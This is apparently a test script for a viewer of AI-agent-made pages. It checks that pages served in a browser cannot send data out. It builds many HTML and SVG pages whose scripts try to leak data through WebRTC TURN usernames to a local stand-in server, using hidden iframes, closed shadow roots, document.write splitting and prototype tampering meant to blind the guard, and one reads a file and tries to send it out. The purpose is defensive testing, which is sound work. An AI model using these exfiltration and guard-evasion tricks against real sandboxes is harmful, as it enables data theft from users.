#!/usr/bin/env python3
"""A page that an agent made, in a real browser: it looks as it was made, and neither it nor a frame inside of it can send anything away."""
import os, shutil, socket, struct, subprocess, sys, tempfile, threading, time
from urllib.parse import quote
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), '..'))
from invented import MIN, Session, live
from agentview.app import App
from agentview.server import Server
from agentview.sources import Home
from agentview.store import Store
ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..')
if not shutil.which('node') or not os.path.isdir(ROOT + '/tools/shot/node_modules/playwright-core'): print('made: SKIPPED, there is no node or no browser here'); sys.exit(0)
now = lambda: int(time.time() * 1000)

# A stand-in for a TURN server. The browser sends the user name only after a first refusal, so it refuses once.
udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); udp.bind(('127.0.0.1', 0)); heard = []
def turn():
    att = lambda k, v: struct.pack('!HH', k, len(v)) + v + b'\0' * (-len(v) % 4)
    while True:
        d, a = udp.recvfrom(4096); heard.append(d); b = att(9, struct.pack('!HBB', 0, 4, 1) + b'Unauthorized') + att(0x14, b'here') + att(0x15, b'once'); udp.sendto(struct.pack('!HH', 0x0113, len(b)) + d[4:20] + b, a)
threading.Thread(target=turn, daemon=True).start()
def call(word, about="'x'"): return f"(()=>{{try{{const p=new RTCPeerConnection({{iceServers:[{{urls:'turn:127.0.0.1:{udp.getsockname()[1]}',username:'{word}'+{about},credential:'x'}}]}});p.createDataChannel('a');p.createOffer().then(o=>p.setLocalDescription(o))}}catch(e){{}}}})()"
in_frame = lambda word: '<script>' + call(word) + '</scr" + "ipt>'
PAGES = {
    'itself.html': f"<!DOCTYPE html><html><head><title>x</title></head><body><script>{call('ITSELF')}</script></body></html>",
    'comment.html': f"<!--<head>--><script>{call('COMMENT')}</script><html><head></head><body>x</body></html>",
    'early.html': f"<script>{call('EARLY')}</script><!DOCTYPE html><html><head></head><body>x</body></html>",
    'srcdoc.html': f"<!DOCTYPE html><body><iframe srcdoc=\"<script>{call('SRCDOC')}</script>\"></iframe></body>",
    'blob.html': f"<!DOCTYPE html><body><script>const f=document.createElement('iframe');f.src=URL.createObjectURL(new Blob([\"{in_frame('BLOB')}\"],{{type:'text/html'}}));document.body.append(f)</script></body>",
    'shadow.html': f"<!DOCTYPE html><body><div id=a></div><script>const r=a.attachShadow({{mode:'closed'}}),f=document.createElement('iframe');f.srcdoc=\"{in_frame('SHADOW')}\";r.append(f)</script></body>",
    'template.html': f"<!DOCTYPE html><body><div><template shadowrootmode=open><iframe srcdoc=\"<script>{call('TEMPLATE')}</script>\"></iframe></template></div></body>",
    'between.html': f"<!DOCTYPE html><body><div id=h><script>0</script><template shadowrootmode=open><b>inside</b><iframe srcdoc=\"<script>{call('BETWEEN')}</script>\"></iframe><p id=d><script>0</script><template shadowrootmode=closed><i>deeper</i><iframe srcdoc=\"<script>{call('DEEPER')}</script>\"></iframe></template></p></template></div></body>",   # the script ends a step of the browser, so the div is seen before it has a shadow root
    'early-root.html': "<!DOCTYPE html><body><script type=module>document.title=h.shadowRoot.querySelector('b').textContent</script><div id=h><template shadowrootmode=open><b>inside</b></template></div></body>",
    'closed.html': f"<!DOCTYPE html><body><div id=h><template a='b'ShadowRootMode='closed'><b>inside</b><iframe srcdoc=\"<script>{call('CLOSED')}</script>\"></iframe></template></div></body>",
    'unsafe.html': f"<!DOCTYPE html><body><div id=a></div><div id=c></div><script>const T='<div><template shadowroot'+'mode=closed><iframe srcdoc=\\''+(\"{in_frame('UNSAFE')}\").replaceAll(\"'\",'&#39;')+'\\'></iframe></template></div>';try{{a.setHTMLUnsafe(T)}}catch{{}}try{{c.append(...Document.parseHTMLUnsafe(T).body.childNodes)}}catch{{}}try{{c.appendHTMLUnsafe(T)}}catch{{}}</script></body>",
    'write.html': f"<!DOCTYPE html><body><script>document.write('<ul id=u><li>one</li>');document.write('<li>two</li></ul><div><template shadowroot')</script>mode=closed><iframe srcdoc=\"<script>{call('WRITE')}</script>\"></iframe></template></div></body>",
    'copy.html': f"<!DOCTYPE html><body><script>const h=document.createElement('div'),r=h.attachShadow({{mode:'closed',clonable:true}}),f=document.createElement('iframe');f.srcdoc=\"{in_frame('COPY')}\";r.append(f);document.body.append(h.cloneNode(true))</script></body>",
    'reads.html': f"<!DOCTYPE html><body><p id=p>nothing</p><script>fetch('config.py').then(r=>r.text()).then(t=>{{p.textContent=t;{call('READ', 't.slice(0,60)')}}}).catch(e=>p.textContent='closed')</script></body>",
    'next.html': f"<!DOCTYPE html><body><a href='second.html'>on</a></body>", 'second.html': f"<!DOCTYPE html><body><h1>Second</h1><script>{call('SECOND')}</script></body>",
    'svg.html': "<!DOCTYPE html><body><a href='drawing.svg'>on</a></body>", 'drawing.svg': f"<svg xmlns='http://www.w3.org/2000/svg' width='90' height='30'><rect width='90' height='30'/><script>{call('DRAWING').replace('=>', '=&gt;')}</script></svg>",
    'good.html': "<!DOCTYPE html><html lang=en><head><link rel=stylesheet href=look.css><script src=plain.js></script><script type=module src=main.js></script></head><body class=a><h1>Good</h1><p id=p></p><img src=drawing.svg><script>localStorage.setItem('a','1')</script></body></html>",
    'look.css': 'h1 { color: rgb(1, 2, 3); }', 'plain.js': 'window.plain = 1;', 'main.js': "import { word } from './word.js'; p.textContent = word + plain + document.documentElement.lang + document.body.className + localStorage.getItem('a') + document.compatMode;", 'word.js': "export const word = 'module';", 'config.py': 'COLOUR = "blue"\n'}
# A page that replaces the functions of the browser which the guard needs, and only then adds a frame
TRICKS = {'ITER': 'Array.prototype[Symbol.iterator]=()=>({next:()=>({done:true})})', 'KIND': 'window.Element=class{}', 'ADDED': "Object.defineProperty(MutationRecord.prototype,'addedNodes',{get:()=>[]})", 'HAS': 'WeakSet.prototype.has=()=>true;to=a.attachShadow({mode:"open"})',
          'WATCH': 'MutationObserver.prototype.observe=function(){this.disconnect()};a.attachShadow({mode:"open"})', 'FILTER': "Object.prototype.attributes=false;Object.prototype.attributeFilter=['x'];try{a.attachShadow({mode:'open'})}catch{}delete Object.prototype.attributes;delete Object.prototype.attributeFilter;to=a.shadowRoot"}
PAGES.update({f'trick-{w}.html': f"<!DOCTYPE html><body><div id=a></div><script>let to=document.body;{t};const f=document.createElement('iframe');f.srcdoc=\"{in_frame(w)}\";to.append(f)</script></body>" for w, t in TRICKS.items()})
with tempfile.TemporaryDirectory() as tmp:
    root, F = f'{tmp}/claude', f'{tmp}/garden'; os.makedirs(F); s = Session(root, F); s.title('custom-title', 'garden work'); s.ask(now() - 60 * MIN, 'Make some pages.')
    for i, (f, text) in enumerate(PAGES.items()): open(f'{F}/{f}', 'w').write(text); s.tool(now() - 50 * MIN + i, now() - 50 * MIN + i + 1, 'Write', data=dict(type='create'), file_path=f'{F}/{f}', content=text)
    s.say(now() - 40 * MIN, 'They are ready.'); live(root, s, status='idle', name='garden')
    store = Store(f'{tmp}/db'); app = App(Home(root, store=store), store, '', opener=False); server = Server(0, app, app.actions())
    for f in (server.serve_forever, app.run): threading.Thread(target=f, daemon=True).start()
    while not app.works or app.home.unread: time.sleep(.05)
    p = subprocess.run(['node', ROOT + '/tests/made.mjs', f'http://127.0.0.1:{server.port}/page?id={s.id}&path={quote(F)}/'], timeout=90); app.stopping = True; app.wake.set()
said = b' '.join(heard); out = sorted({w for w in ('ITSELF', 'COMMENT', 'EARLY', 'SRCDOC', 'BLOB', 'SHADOW', 'TEMPLATE', 'BETWEEN', 'DEEPER', 'CLOSED', 'UNSAFE', 'WRITE', 'COPY', 'READ', 'SECOND', 'DRAWING', *TRICKS) if w.encode() in said})
if out or heard: print('WRONG something went out:', out, len(heard), 'packets')
print('made:', 'all right' if not (p.returncode or heard) else 'wrong'); sys.exit(1 if p.returncode or heard else 0)
